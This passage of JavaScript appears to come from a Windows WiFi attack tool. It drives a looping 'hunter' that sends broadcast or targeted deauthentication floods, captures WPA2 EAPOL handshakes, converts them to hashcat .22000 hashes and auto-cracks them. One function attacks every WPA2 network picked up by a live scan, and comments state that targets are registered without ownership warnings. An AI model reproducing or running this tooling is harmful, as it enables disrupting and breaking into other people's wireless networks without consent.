        broadcast = true; // seguir con broadcast aunque no haya STAs detectadas
      } else {
        broadcast = true;
      }
      log('[cazador] ' + ((cs && cs.message) || 'sin clientes reales') +
          ' — deauth BROADCAST igual (' + window._hunterNoClientCycles + '/' + MAX_NO_CLIENT_CYCLES + 'º): fuerza la reconexión de ' +
          'los clientes idle.', 'warn');
    } else {
      window._hunterNoClientCycles = 0;
      const sta = clients[0];
      log('[cazador] ciclo ' + cy + ': cliente real ' + sta + ' → deauth ' + (broadcast ? 'BROADCAST' : 'dirigido a ' + sta) + ' + watcher EAPOL.', 'info');
    }
    // P4: deauth en CADA ciclo (dirigido si hay STA real, broadcast si no).
    // Antes, con «sin clientes», el cazador no emitía deauth y el cliente idle
    // jamás recibía M1/M2 → nunca había material EAPOL.
    if (stale()) return; // no transmitir si el objetivo cambió durante detect_clients
    log('[cazador] deauth ' + (broadcast ? 'BROADCAST' : 'dirigido a ' + clients[0]) + '.', 'info');
    const r = await window.deauthBurst({ bssid: t.bssid, ssid: t.ssid, channel: t.channel, target_mac: broadcast ? null : clients[0], _hunter: true, sustained: true, watch_secs: 90 });
    if (stale()) return;
    const st = window._hunterStats || (window._hunterStats = { passes: 0, frames: 0, packets: 0, eapol: 0 });
    st.passes += (r && r.passes) || 0;
    st.frames += ((r && r.passes) || 0) * 2;
    const mp = /\((\d+)\s+paquetes\)/.exec(String((r && r.message) || ''));
    if (mp) st.packets += parseInt(mp[1]) || 0;
    if (r && r.success) st.eapol++;
    if (cy % 3 === 0) {
      log('[cazador] RESUMEN ' + cy + ' ciclos · ' + st.passes + ' ráfagas · ' + st.frames +
          ' frames con TXDONE · ' + st.packets + ' paquetes capturados · ' + st.eapol +
          ' EAPOL · ' + (st.eapol ? 'material capturado' : 'sin material todavía'), 'info');
    }
    // E0-Linux: RX RAW del RT73 (EP 0x81) + conversor, igual que en Linux.
    if (r && r.success) {
      try {
        const rx = await window.__invoke('usb_raw_rx', { durationSecs: 18 });
        if (!(rx && rx.success && rx.output_file)) {
          log('[cazador] RX raw falló: ' + String((rx && rx.message) || '?').slice(0, 100), 'warn');
        } else {
          const conv = await window.__invoke('convert_ethernet_eapol', { pcapPath: rx.output_file, ssid: t.ssid, bssid: t.bssid });
          const hashes = parseInt(conv && conv.hashes || 0) || 0;
          log('[cazador] RX raw ' + (rx.packets || 0) + ' pkts → ' +
              (hashes > 0 ? '⚡ EAPOL válido: ' + hashes + ' hash(es) → ' + (conv && conv.output_file) : 'EAPOL sin hash válido'),
              hashes > 0 ? 'ok' : 'warn');
          if (hashes > 0) {
            if (stale()) return; // el objetivo cambió mientras se capturaba
            hunterStatus('⚡ capturado');
            pauseHunterForAttack();
            await autoCrackHandshake(conv.output_file, t.ssid, t.bssid);
            return;
          }
        }
      } catch (e) { log('[cazador] RX/conv error: ' + e, 'warn'); }
    }
    if (window._hunterPaused) log('[cazador] ciclo ' + cy + ' abortado por inicio de ataque (pausa).', 'info');
    else if (window._hunterStopRequested) log('[cazador] ciclo ' + cy + ' abortado por Detener.', 'warn');
    else log('[cazador] ciclo ' + cy + ' sin material' + (r && r.message ? ' · ' + String(r.message).slice(0, 120) : '') + '.', 'warn');
  } catch (e) {
    if (e && e.code === 'TX_NOT_WINUSB') {
      log('[cazador] DETENIDO: ' + String(e), 'error');
      hunterStatus('⚠ prepara TX (WinUSB)');
      stopHunter('RT3070 no está en WinUSB');
      return;
    }
    log('[cazador] error en ciclo ' + cy + ': ' + String(e) + '.', 'error');
  } finally {
    window._hunterRunning = false;
    // Solo el ciclo vigente puede reprogramarse: un ciclo viejo (objetivo
    // cambiado o caza detenida) no debe revivir el bucle ni repetir TX.
    if (gen === window._hunterGen && window._hunterActive && !window._hunterStopRequested) {
      window._hunterTimer = setTimeout(() => hunterCycle(gen), 15000);
    }
  }
}
window.maybeAutoHunter = function () {
  // M-09 (decisión del usuario 2026-11-23): NO reanudar la caza al abrir la
  // app ni tras reiniciar Windows. Se conserva el nombre de la función para
  // no romper el cableado/auditoría, pero ahora SOLO limpia el objetivo
  // persistido. La caza NO arranca por seleccionar red (D-19); requiere pulsar
  // Atacar (el objetivo se registra sin avisos de propiedad).
  try { localStorage.removeItem(HUNTER_KEY); } catch {}
  if (window._hunterActive) stopHunter('arranque sin reanudación automática');
  log('[cazador] sin reanudación al abrir (M-09): la caza anterior no se reanuda sola. Elige un objetivo y pulsa Atacar; con auto-caza activada seguirá en bucle tras el ataque.', 'info');
};
// Al cerrar la app tampoco debe quedar un objetivo pendiente para el próximo
// arranque (ni caza en segundo plano esperando un reinicio).
window.addEventListener('beforeunload', function () {
  try { localStorage.removeItem(HUNTER_KEY); } catch {}
  try { if (typeof stopHunter === 'function') stopHunter('cierre de la app'); } catch {}
});

// E0-29: caza masiva DINÁMICA. Los objetivos NO son una lista fija: salen del
// scan_wifi real, así que funciona con cualquier red presente en el entorno.
window.huntAllNetworks = async function () {
  if (window._huntAllRunning) { log('[cazador-masivo] ya hay una pasada en curso.', 'warn'); return { ok: false }; }
  if (attackIsBusy() || window._simpleOrchestrating) {
    log('[cazador-masivo] hay un ataque en curso; se omite para no solapar TX.', 'warn');
    return { ok: false };
  }
  window._huntAllRunning = true;
  window._huntAllStop = false;
  try {
    const rep = await window.__invoke('detect_adapters');
    const roles = window.uifipillPickRoles((rep && rep.adapters) || []);
    const ad = roles.monitor;
    const scan = await window.__invoke('scan_wifi');
    const all = ((scan && scan.networks) || []).filter(n => n && n.bssid && /WPA2|WPA/i.test(n.security || '') && Number(n.channel) > 0);
    log('[cazador-masivo] ' + all.length + ' redes WPA2 del scan (cualquier red, sin lista fija).', 'info');
    let ok = 0, fail = 0;

    if (!ad) {
      // 2026-12-03: sin monitor (AIC8800D80 sola) la única vía MEDIDA es el
      // handshake de 1 paso por WinUSB. Cada red eleva UAC una vez.
      if (!window.uifipillIsAic(roles.any)) throw new Error('sin adaptador con modo monitor');
      log('[cazador-masivo] sin monitor; AIC8800D80: handshake de 1 paso por red (UAC por objetivo).', 'warn');
      for (const n of all) {
        if (window._huntAllStop || window._simpleStop) { log('[cazador-masivo] detenido por el usuario.', 'warn'); break; }
        if (!n.ssid || !window.channelToFreqMhz(n.channel)) {
          fail++;
          log('[cazador-masivo] ' + n.bssid + ': sin SSID/canal utilizable (red oculta o canal raro).', 'warn');
          continue;
        }
        if (!(await window.ensureAttackTargetAuthorized({ bssid: n.bssid, ssid: n.ssid, channel: n.channel, source: 'huntAllNetworks/aic' }))) {
          fail++;
          log('[cazador-masivo] ' + (n.ssid || n.bssid) + ': omitida: objetivo sin BSSID válido.', 'warn');
          continue;
        }
        const r = await window.runAicHandshake({ bssid: n.bssid, ssid: n.ssid, channel: n.channel });
        if (r && r.success && r.hash22000) {
          ok++;
          log('[cazador-masivo] ⚡ ' + n.ssid + ': .22000 → ' + r.hash22000 + (r.cracked ? ' · .cracked: ' + r.cracked : ''), 'ok');
        } else {
          fail++;
          log('[cazador-masivo] ' + n.ssid + ': sin material (' + String((r && r.message) || '?').slice(0, 90) + ')', 'warn');
        }
      }
      log('[cazador-masivo] FIN: ' + ok + ' con material, ' + fail + ' sin material.', 'info');
      return { ok: true, captured: ok, failed: fail, total: all.length };
    }

    for (let i = 0; i < all.length; i++) {
      if (window._huntAllStop || window._simpleStop) { log('[cazador-masivo] detenido por el usuario.', 'warn'); break; }
      const n = all[i];
      try {
        if (!(await window.ensureAttackTargetAuthorized({ bssid: n.bssid, ssid: n.ssid, channel: n.channel, source: 'huntAllNetworks/monitor' }))) {
          fail++;
          log('[cazador-masivo] ' + (n.ssid || n.bssid) + ': omitida: objetivo sin BSSID válido.', 'warn');
          continue;
        }
        await window.__invoke('activate_monitor', { ifaceGuid: ad.guid, channel: n.channel });
        await window.__invoke('set_monitor_channel', { ifaceGuid: ad.guid, channel: n.channel });
        // El gatillo de cliente falso (wifi_probe_trigger) está RETIRADO: su M2
        // no es crackeable. Se exige un cliente REAL antes de deautenticar.
        let target = null;
        try {
          const cs = await window.__invoke('detect_clients', { ifaceGuid: ad.guid, bssid: n.bssid, durationSecs: 15 });
          const known = new Set(all.map(x => String(x.bssid || '').toUpperCase()));
          target = ((cs && cs.clients) || []).map(m => String(m).toUpperCase())
            .find(m => /^([0-9A-F]{2}:){5}[0-9A-F]{2}$/.test(m) && !known.has(m)) || null;
        } catch (e) { log('[cazador-masivo] detect_clients: ' + e, 'warn'); }
        if (!target) {
          fail++;
          log('[cazador-masivo] ' + (i + 1) + '/' + all.length + ' ' + n.ssid + ': sin clientes reales (no se fabrica material).', 'warn');
          continue;
        }
        const burst = await window.deauthBurst({ bssid: n.bssid, ssid: n.ssid, channel: n.channel, target_mac: target, _hunter: false, sustained: false, watch_secs: 60 });
        const hashFile = burst && burst.output_file;
        const hashes = parseInt(burst && burst.hashes || 0) || 0;
        if (hashFile && /\.22000$/i.test(hashFile) && hashes > 0) {
          ok++;
          log('[cazador-masivo] ⚡ ' + n.ssid + ': ' + hashes + ' hash(es) → ' + hashFile, 'ok');
          await autoCrackHandshake(hashFile, n.ssid, n.bssid);
        } else {
          fail++;
          log('[cazador-masivo] ' + n.ssid + ': sin EAPOL/hash (' + String((burst && burst.message) || 'sin material').slice(0, 90) + ')', 'warn');
        }
      } catch (e) { fail++; log('[cazador-masivo] ' + n.ssid + ': ' + e, 'error'); }
    }
    try { await window.__invoke('restore_managed', { ifaceGuid: ad.guid }); } catch (e) {}
    log('[cazador-masivo] FIN: ' + ok + ' con material, ' + fail + ' sin material. Radio en managed.', 'info');
    return { ok: true, captured: ok, failed: fail, total: all.length };
  } finally { window._huntAllRunning = false; }
};

// Devolver la radio a managed al terminar un ataque (si quedó en monitor).
async function restoreRadioAfterAttack() {
  try {
    const rep = await window.__invoke('detect_adapters');
    const ad = window.uifipillPickRoles((rep && rep.adapters) || []).monitor;
    if (!ad) return;
    const st = await window.__invoke('monitor_status', { ifaceGuid: ad.guid });
    if (st && /monitor/i.test(st.mode || '')) {
      const rr = await window.__invoke('restore_managed', { ifaceGuid: ad.guid });
      if (rr && rr.success) log('[radio] adaptador devuelto a managed tras el ataque.', 'info');
      else log('[radio] restore_managed NO confirmado: ' + ((rr && rr.message) || 'sin respuesta') + ' (la radio podría seguir en monitor).', 'warn');
    }
  } catch (e) { /* no bloquear el cierre del ataque */ }
}

// Si un ataque dejó la radio en monitor, netsh ve 0 redes. Recuperar antes
// de culpar a la señal o de lanzar el scan USB crudo (RX sorda del RT3070).
async function recoverScanIfMonitor() {
  try {
    const rep = await window.__invoke('detect_adapters');
    // Elegir la radio WiFi real (RT73), no el primer adaptador con GUID:
    // el RT3070 ahora está en WinUSB y no es un adaptador "Wi-Fi" para netsh.
    const ads = ((rep && rep.adapters) || []).filter(a => a.guid);
    const roles = window.uifipillPickRoles(ads);
    const ad = roles.monitor || roles.any;
    if (!ad) return null;
    const st = await window.__invoke('monitor_status', { ifaceGuid: ad.guid });
    if (!st || !/monitor/i.test(st.mode || '')) return null;
    log('[scan] adaptador en modo monitor: restaurando managed y reescaneando…', 'warn');
    await window.__invoke('restore_managed', { ifaceGuid: ad.guid });
    await new Promise(r => setTimeout(r, 2500));
    const retry = await window.__invoke('scan_wifi');
    const nets = (retry && retry.networks) || [];
    if (nets.length) { log('[scan] recuperado: ' + nets.length + ' redes tras restore_managed.', 'ok'); return nets; }
    // El driver puede quedar sordo aunque el OID dijera OK: reset elevado
    // (disable/enable) con UAC. Es la única recuperación fiable medida.
    log('[scan] el driver sigue sordo; lanzando reparación elevada (puede salir UAC)…', 'warn');
    try {
      const reset = await window.__invoke('wifi_reset_admin', { ifaceName: ad.name });
      if (!(reset && reset.success)) log('[scan] reparación elevada falló: ' + ((reset && reset.stderr) || '?'), 'error');
      await new Promise(r => setTimeout(r, 9000));
      const again = await window.__invoke('scan_wifi');
      const finalNets = (again && again.networks) || [];
      if (finalNets.length) { log('[scan] recuperado: ' + finalNets.length + ' redes tras reset elevado.', 'ok'); return finalNets; }
    } catch (e) { log('[scan] reparación elevada: ' + e, 'error'); }
    return null;
  } catch (e) { return null; }
}

// ── Scan handler ──────────────────────────────────────────────────────────
// `opts.auto` = escaneo de arranque (no dispara el recuento de clientes: evita
// rebindear la antena ~30 s nada mas abrir, E0-36).
// 1.0.107: tras un escaneo pospuesto por captura en curso, re-disparar
// doScan cuando la antena se libere (un solo timer pendiente, tope ~120 s).
// Sin esto el status quedaba en "pospuesto" hasta el rescan manual.
let _scanRetryTimer = null;
function scheduleScanRetryAfterBusy() {
  if (_scanRetryTimer) return;
  let tries = 0;
  const tick = () => {
    _scanRetryTimer = null;
    if (window._aicBusy || window._autoMeasuring) {
      if (++tries <= 24) _scanRetryTimer = setTimeout(tick, 5000);
      return;
    }
    window.doScan();
  };
  _scanRetryTimer = setTimeout(tick, 5000);
}

window.doScan = async function (opts = {}) {
  const btn = $('scanBtn');
  if (btn) { btn.disabled = true; btn.textContent = 'Escaneando…'; }
  $('status-txt').textContent = 'Escaneando…';
  $('count-pill').style.display = 'none';
  log('Comando scan_wifi enviado al proceso Rust…', 'info');

  const t0 = performance.now();

  try {
    let result = await window.__invoke('scan_wifi');
    const ms = Math.round(performance.now() - t0);

    if (result?.error || !(result?.networks || []).length) {
      const recovered = await recoverScanIfMonitor();
      if (recovered) result = { networks: recovered };
    }

    if (result?.error) {
      // Mismo caso transitorio que networks==0 pero por la vía `error`:
      // reintentar netsh tras una sesión AIC antes de rendirse (cont. 83).
      const sinceCapE = window._aicLastCaptureEnd ? (Date.now() - window._aicLastCaptureEnd) : 1e9;
      const huntE = !!(window._aicHuntActive || window._hunterPaused || window._aicBusy || window._autoMeasuring); // 1.0.107
      if (sinceCapE < 120000 || huntE) {
        log('[scan] netsh aún sin redes tras captura AIC; reintentando…', 'info');
        const retryStartE = Date.now();
        const retryUntilE = retryStartE + 30000;
        while ((Date.now() < retryUntilE || ((window._aicBusy || window._autoMeasuring) && Date.now() < retryStartE + 120000)) && result?.error) {
          await new Promise((r) => setTimeout(r, 1500));
          try {
            const rr = await window.__invoke('scan_wifi');
            if (rr && !rr.error && (rr.networks || []).length) { result = rr; break; }
            if (rr) result = rr;
          } catch (e) { /* reintento */ }
        }
      }
      if (result?.error) {
        // 1.0.106: con captura AIC en curso netsh no puede ver la antena
        // (WinUSB): no vaciar tabla/selección (perdería el objetivo de un
        // ataque en espera; medido 2026-12-11 00:04). Escaneo pospuesto.
        if (window._aicBusy || window._autoMeasuring) {
          log('[scan] captura AIC en curso: netsh no puede ver la antena (WinUSB); se conserva la tabla y la selección anteriores (escaneo pospuesto, no vacío).', 'warn');
          renderHeader(`${ms} ms · ${(lastNets || []).length} red(es) conservadas (captura en curso)`);
          $('status-txt').textContent = 'Escaneo pospuesto (captura en curso)';
          $('count-pill').style.display = 'inline';
          scheduleScanRetryAfterBusy(); // 1.0.107
          return;
        }
        log(`ERROR: ${result.error}`, 'error');
        renderHeader(`Error · ${result.error}`);
        lastNets = []; syncTargetList(); renderRows([]);
        $('status-txt').textContent = 'Error';
        // Sin límites: si netsh no ve nada (antena rebindeada a WinUSB — no es
        // «WiFi» para netsh), intenta el scan USB crudo antes de rendirse.
        log('Intentando escaneo USB crudo como alternativa…', 'info');
        const okUsb = await window.usbRawScan();
        $('status-txt').textContent = okUsb ? 'Listo · USB crudo' : 'Error';
        $('count-pill').style.display = 'inline';
        return;
      }
    }

    const nets = result?.networks || [];
    // Con 0 redes transitorio (re-enumerando tras AIC) NO se pisa lastNets
    // ni la tabla: se conserva lo anterior hasta que el reintento decida.
    if (nets.length > 0) lastNets = [...nets];   // guarda para el panel de ataque
    if (nets.length > 0) syncTargetList();       // refresca el selector BSSID
    log(`Escaneo completado en ${ms} ms · ${nets.length} redes encontradas`, 'info');
    renderHeader(`${ms} ms · ${nets.length} red${nets.length === 1 ? '' : 'es'} encontrada${nets.length === 1 ? '' : 's'}`);
    // E0-35: no heredar contadores de redes que ya no están en este escaneo.
    // OJO: con 0 redes NO se borran (es el caso transitorio de arriba; se
    // podan al fusionar la siguiente medición o al llegar un scan con redes).
    if (nets.length > 0) pruneClientStateToNets(nets);
    if (nets.length > 0) renderRows(nets);
    if (nets.length === 0) {
      // P2: tras una captura AIC el dongle vuelve a vendor, pero Windows tarda
      // unos s en re-enumerar la interfaz WiFi (netsh=0 TRANSITORIO). Esperar y
      // reintentar netsh antes de saltar al scan USB crudo (RT3070, que aqui no
      // tiene chip y da exit 1 = ruido enganoso).
      const sinceCap = window._aicLastCaptureEnd ? (Date.now() - window._aicLastCaptureEnd) : 1e9;
      const huntActive = !!(window._aicHuntActive || window._hunterPaused || window._aicBusy || window._autoMeasuring); // F7 cont.88 + 1.0.106
      if (sinceCap < 120000 || huntActive) {
        log('[scan] re-enumeracion WiFi tras captura/cazador AIC; esperando y reintentando netsh…', 'info');
        const retryStart = Date.now();
        const retryUntil = retryStart + 30000;
        // 1.0.106: si la captura sigue en curso, el reintento se extiende
        // con ella (tope 120 s): rendirse a los 30 s vaciaba la tabla a
        // mitad de una captura de ~70-110 s.
        while (Date.now() < retryUntil || ((window._aicBusy || window._autoMeasuring) && Date.now() < retryStart + 120000)) {
          await new Promise((r) => setTimeout(r, 1500));
          try {
            const rr = await window.__invoke('scan_wifi');
            const rn = (rr && rr.networks) || [];
            if (rn.length) {
              lastNets = [...rn]; syncTargetList(); renderRowsKeepSelection(rn);
              pruneClientStateToNets(rn); // F8 cont.88: no arrastrar claves viejas tras reintento
              renderHeader(`${ms} ms · ${rn.length} redes encontradas`);
              $('status-txt').textContent = 'Listo'; $('count-pill').style.display = 'inline';
              window.scheduleAutoMeasure();
              return;
            }
          } catch (e) { /* reintento */ }
        }
      }
      // 1.0.106: con captura AIC en curso netsh NO puede ver nada (la
      // antena está en WinUSB): vaciar tabla/lista perdería el objetivo de
      // un ataque en espera (medido 2026-12-11 00:04). Se conserva todo y
      // el escaneo queda pospuesto, no vacío.
      if (window._aicBusy || window._autoMeasuring) {
        log('[scan] captura AIC en curso: netsh no puede ver la antena (WinUSB); se conserva la tabla y la selección anteriores (escaneo pospuesto, no vacío).', 'warn');
        renderHeader(`${ms} ms · ${(lastNets || []).length} red(es) conservadas (captura en curso)`);
        $('status-txt').textContent = 'Escaneo pospuesto (captura en curso)';
        $('count-pill').style.display = 'inline';
        scheduleScanRetryAfterBusy(); // 1.0.107
        return;
      }
      // Sin límites: netsh ve 0 redes → scan USB crudo automático (hopping 1-13).
      // Recién aquí se vacían tabla/lista (antes se conservó lo anterior).
      lastNets = []; syncTargetList(); renderRows([]);
      log('netsh ve 0 redes — lanzando escaneo USB crudo automáticamente…', 'info');
      const okUsb = await window.usbRawScan();
      $('status-txt').textContent = okUsb ? 'Listo · USB crudo' : 'Sin redes';
      $('count-pill').style.display = 'inline';
      return;
    }
    $('status-txt').textContent = 'Listo';
    $('count-pill').style.display = 'inline';
    // E0-35/E0-36 + cont. 74: la medición automática pasiva se PROGRAMA con
    // 20 s de margen tras el escaneo (incluido el de arranque). Si el usuario
    // ataca antes, ni siquiera empieza; si ya empezó, Atacar la precancela.
    // Antes arrancaba a los 250 ms y bloqueaba el primer ataque ~1 min.
    window.scheduleAutoMeasure();
  } catch (err) {
    const msg = String(err);
    log(`FATAL: ${msg}`, 'error');
    renderHeader('Error de conexión');
    renderRows([]);
  } finally {
    if (btn) {
      btn.disabled = false;
      // innerHTML (no textContent): la entidad &#x1F50D; debe parsearse como 🔍.
      btn.innerHTML = '&#x1F50D; Escanear ahora';
    }
  }
};

// Botón "Rescan/refrescar": reescanear SIN recargar la app ni borrar logs.
window.rescanNow = async function () {
  log('[rescan] Reescaneando redes…', 'info');
  try { await window.doScan(); } catch (e) { log('[rescan] ' + e, 'warn'); }
  // re-sincronizar objetivo con lo que haya quedado en pantalla (sin borrar logs)
  try { if (window.renderTargetBar) window.renderTargetBar(); } catch (e) {}
  return true;
};

function renderHeader(text) {
  let pill = $('count-pill');
  if (!pill) return;
  pill.textContent = text;
  pill.style.display = 'inline';
}

function renderRows(nets) {
  const tbody = $('net-tbody');
  if (!tbody) return;
  const sel = valOrEmpty(($('attack-bssid') || {}).value);
  const selUpper = String(sel || '').toUpperCase();
  tbody.innerHTML = rowsHtml(nets);
  if (!selUpper) return;
  // F14 cont.88: re-render no pierde la fila seleccionada.
  document.querySelectorAll('#net-tbody tr').forEach(tr => {
    if (String(tr.dataset.bssid || '').toUpperCase() === selUpper) tr.classList.add('selected');
  });
}

// Event delegation for row clicks (evita escapes rotos en onclick)
document.getElementById('net-tbody')?.addEventListener('click', function (e) {
  try {
    // E0-35/UI 2026-12-24: clic en «Clientes» despliega la fila de MACs agrupadas
    // por BSSID bajo la red (sin popup y sin cambiar de tab).
    const cc = e.target.closest('.client-count');
    if (cc) {
      e.stopPropagation();
      const key = cc.dataset.bssid || '';
      const rows = document.querySelectorAll('#net-tbody tr.client-detail-row');
      let target = null;
      rows.forEach(r => {
        if (r.dataset.detailFor === key) target = r;
        else r.style.display = 'none';
      });
      if (target) target.style.display = target.style.display === 'none' ? '' : 'none';
      return;
    }
    const tr = e.target.closest('tr');
    if (!tr || !tr.dataset.bssid) return;
    const bssid    = tr.dataset.bssid;
    const ssid     = tr.dataset.ssid || 'Red oculta';
    const signal   = parseInt(tr.dataset.signal) || 0;
    const channel  = parseInt(tr.dataset.channel) || 0;
    const security = tr.dataset.security || 'Abierta';
    selectNetwork(bssid, ssid, signal, channel, security);
  } catch (e) {
    log(`Error al seleccionar red: ${e}`, 'error');
  }
});

// ── Attack helpers: state & select ──────────────────────────────────────────
let lastNets = []; // last scan result — feeds attack BSSID dropdown

// ── E0-35/E0-36: clientes vistos por red (captura pasiva, sin TX) ───────────
// Caché BSSID -> { clients: [MAC...], seconds, route, measuredAt }. Sin entrada =
// «–» en la tabla (nunca un 0 inventado). `_clientSkips` guarda el motivo de las
// redes que NO se pudieron medir (canal no sintonizable, 0 tramas...).
window._clientCounts = window._clientCounts || {};
window._clientSkips = window._clientSkips || {};
window._clientsScanBusy = false;
window._clientsCancel = false;

// Checkbox «medir clientes» (persistido): el recuento automático se puede
// desactivar sin perder el botón manual.
window._autoClientsEnabled = function () {
  const c = $('autoClientsChk');
  return c ? !!c.checked : true;
};
(function initAutoClientsToggle() {
  const chk = $('autoClientsChk');
  if (!chk) return;
  let saved = null;
  try { saved = localStorage.getItem('uifipill.autoClients'); } catch (e) { /* sin storage */ }
  chk.checked = saved === null ? true : saved === '1';
  chk.addEventListener('change', () => {
    try { localStorage.setItem('uifipill.autoClients', chk.checked ? '1' : '0'); } catch (e) { /* sin storage */ }
    if (!chk.checked) clearAutoMeasureTimer(); // F13 cont.88
    log('[clientes] recuento automático ' + (chk.checked ? 'activado' : 'desactivado')
      + ' (el botón «Contar clientes» sigue disponible).', 'info');
  });
})();

// Progreso por canal del recuento (evento `clients-progress` del backend).
listen('clients-progress', (ev) => {
  const p = (ev && ev.payload) || {};
  if (!window._clientsScanBusy) return;
  const btn = $('scanClientsBtn');
  if (btn && p.total) {
    const ch = p.channel ? `CH${p.channel} ` : '';
    btn.innerHTML = `&#x1F465; ${ch}${Math.min(p.done || 0, p.total)}/${p.total}`;
  }
  const st = $('clients-scan-status');
  if (st && p.message) st.textContent = p.message;
  // Detalle en el log de la UI (petición del usuario): cada canal medido y
  // el salto a la ruta AIC se dicen en la consola, no solo en el botón.
  if (p.message && (p.phase === 'channel-done' || p.phase === 'aic')) {
    log('[clientes] ' + p.message, 'info');
  }
});

function renderRowsKeepSelection(nets) {
  renderRows(nets);
  const sel = valOrEmpty(($('attack-bssid') || {}).value);
  if (!sel) return;
  const selUpper = String(sel).toUpperCase();
  document.querySelectorAll('#net-tbody tr').forEach(tr => {
    if (String(tr.dataset.bssid || '').toUpperCase() === selUpper) tr.classList.add('selected');
  });
}

// F8/F9 cont.88: podar claves de redes que ya no están en el escaneo,
// incluido `_clientSkips`, no solo contadores medidos.
function pruneClientStateToNets(nets) {
  const keep = new Set((nets || []).map(n => String((n && n.bssid) || '').toUpperCase()).filter(Boolean));
  window._clientCounts = window._clientCounts || {};
  window._clientSkips = window._clientSkips || {};
  Object.keys(window._clientCounts).forEach(k => { if (!keep.has(k)) delete window._clientCounts[k]; });
  Object.keys(window._clientSkips).forEach(k => { if (!keep.has(k)) delete window._clientSkips[k]; });
}

// Añade «👥 N» al pie de la red seleccionada SIN acumular texto (B6).
function refreshSabClients() {
  const meta = $('sab-meta');
  if (!meta) return;
  const base = meta.dataset.base || (meta.textContent || '').split(' · 👥')[0];
  meta.dataset.base = base;
  // 1.0.106: lectura silenciosa — sin fallback a getSelectedBssid(), que
  // loguea un WARN "Selecciona un objetivo…" en cada medición sin selección.
  const bssid = valOrEmpty(($('attack-bssid') || {}).value);
  const cc = bssid ? (window._clientCounts || {})[String(bssid).toUpperCase()] : null;
  meta.textContent = base + (cc ? ` · 👥 ${(cc.clients || []).length} cliente(s) vistos` : '');
}

// Recuento pasivo para TODAS las redes del último escaneo. Ruta automática:
// monitor Npcap si hay adaptador monitor-capable; si no, AIC por WinUSB (un
// solo UAC). Se lanza tras cada escaneo/rescan/arranque (vía
// scheduleAutoMeasure, cont. 79) y desde «Contar clientes».
window.scanAllClientCounts = async function (manual) {
  if (window._clientsScanBusy) {
    log('[clientes] ya hay un recuento en curso; se omite.', 'info');
    return false;
  }
  // OJO: _aicHuntActive NO bloquea (cont. 78/79): el cazador en bucle lo
  // mantiene activo también entre intentos; si despierta durante la
  // medición, su runAicHandshake espera a _aicBusy (P1) y sigue después.
  if (window._aicBusy || _attackBusy || window._hunterActive) {
    log('[clientes] ataque/captura en curso; no se mide ahora' + (manual ? ' (repítelo al terminar)' : '') + '.', 'warn');
    return false;
  }
  let nets = (lastNets || []).filter(n => n && n.bssid && parseInt(n.channel) > 0);
  if (!nets.length) {
    if (manual) log('[clientes] escanea primero para conocer los canales.', 'warn');
    return false;
  }
  // La fuente de clientes es Linux/RT73, no el escaneo Windows: sus BSSIDs
  // pueden no estar en lastNets (AIC/Npcap) y se filtrarían a 0. Hizo falta
  // un escaneo iw para que los targets de conteo coincidan con los clientes.
  try {
    const lr = await window.__invoke('linux_scan_networks');
    if (lr && lr.success && Array.isArray(lr.networks) && lr.networks.length) {
      const merged = [...(lastNets || [])];
      const seen = new Set(merged.map(n => String(n.bssid || '').toUpperCase()));
      for (const n of lr.networks) {
        const k = String(n.bssid || '').toUpperCase();
        if (!k || seen.has(k)) continue;
        seen.add(k);
        merged.push(n);
      }
      nets = merged.filter(n => n && n.bssid && parseInt(n.channel) > 0);
      // Se descartan filas sintéticas de mediciones anteriores
      // ("(NOT ASSOCIATED)", 00:00:00:00:00:00, source=linux-clients).
      const clean = merged.filter(n =>
        n && n.bssid &&
        n.bssid !== '00:00:00:00:00:00' &&
        String(n.bssid).toUpperCase() !== '(NOT ASSOCIATED)' &&
        n.source !== 'linux-clients'
      );
      lastNets.length = 0;
      lastNets.push(...clean);
      log(`[clientes] Linux: ${lr.networks.length} red(s) de escaneo añadidas a la fuente de clientes.`, 'info');
    }
  } catch (e) { log('[clientes] linux_scan_networks: ' + e, 'warn'); }
  // Nueva medición = no heredar resultados viejos. Sin `per_network`, las redes
  // quedan `–`; con `clients:[]`, `0`; `skipped[]`, motivo real; nunca `0/N`
  // falso por resultados de una captura anterior.
  const scannedKeys = new Set(nets.map(n => String(n.bssid).toUpperCase()));
  // Los contadores anteriores NO se borran al empezar: se podan al fusionar
  // (medidos/skipped) para que la columna no parpadee a «–» mientras mide
  // (cont. 83). El estado «midiendo…» ya lo indica la UI.
  // Orden por señal: si hay más canales que el máximo, se muestrean los mejores.
  const sorted = [...nets].sort((a, b) => (b.signal || 0) - (a.signal || 0));
  const bssids = sorted.map(n => n.bssid);
  const channels = sorted.map(n => parseInt(n.channel) || 0);
  window._clientsScanBusy = true;
  window._clientsCancel = false;
  window._aicBusy = true; // una captura a la vez (monitor o rebind AIC)
  window._autoMeasuring = true; // Atacar la puede precancelar (cont. 70)
  const btn = $('scanClientsBtn');
  const stopBtn = $('scanClientsStopBtn');
  const status = $('clients-scan-status');
  if (btn) { btn.disabled = true; btn.innerHTML = '&#x1F465; Midiendo…'; }
  if (stopBtn) stopBtn.style.display = '';
  if (status) status.textContent = '⏳ clientes: midiendo…';
  try {
    // Linux-only: una pasada por canal con airodump-ng en WSL2. El motor
    // adjunta/detachea la antena USB; no hay fallback Npcap/AIC.
    const cfg = (window._appConfig && window._appConfig.clientsScan) || {};
    const secs = Math.max(6, parseInt(cfg.secondsPerFreq, 10) || 6);
    const byChannel = new Map();
    const fiveGhz = [];
    nets.forEach(n => {
      const ch = parseInt(n.channel) || 0;
      if (ch > 14) { fiveGhz.push(n); return; }
      if (ch <= 0) return;
      if (!byChannel.has(ch)) byChannel.set(ch, []);
      byChannel.get(ch).push(n);
    });
    const perNetwork = [];
    const skipped = [];
    const seenChannels = new Set();
    let lastMsg = '';
    const nets24 = [...byChannel.values()].flat();
    // Una pasada global 2,4 GHz (airodump sin -c): la probado con clientes y
    // evita falsos «0» por ventana/cambio de canal de N pasadas por canal.
    if (!window._clientsCancel) {
      if (btn) btn.innerHTML = '&#x1F465; Global';
      if (status) status.textContent = '⏳ clientes: pasada global 2,4 GHz…';
      try {
        const r = await linuxClientsScanFallback(0, Math.max(20, secs));
        if (r && r.success) {
// Las filas BSS del CSV de airodump incluyen APs que el escaneo iw no
        // vio (44:3B..., B4:B0..., CC:ED...); se añaden antes de agrupar.
        const aps = (r.aps || []).filter(a => a && a.channel > 0 && a.channel <= 14);
        aps.forEach(a => {
          const k = String(a.bssid || '').toUpperCase();
          if (!k || nets24.some(n => String(n.bssid || '').toUpperCase() === k)) return;
          nets24.push({ bssid: k, ssid: a.essid || '', channel: a.channel, freq: 0, signal: 0, security: '' });
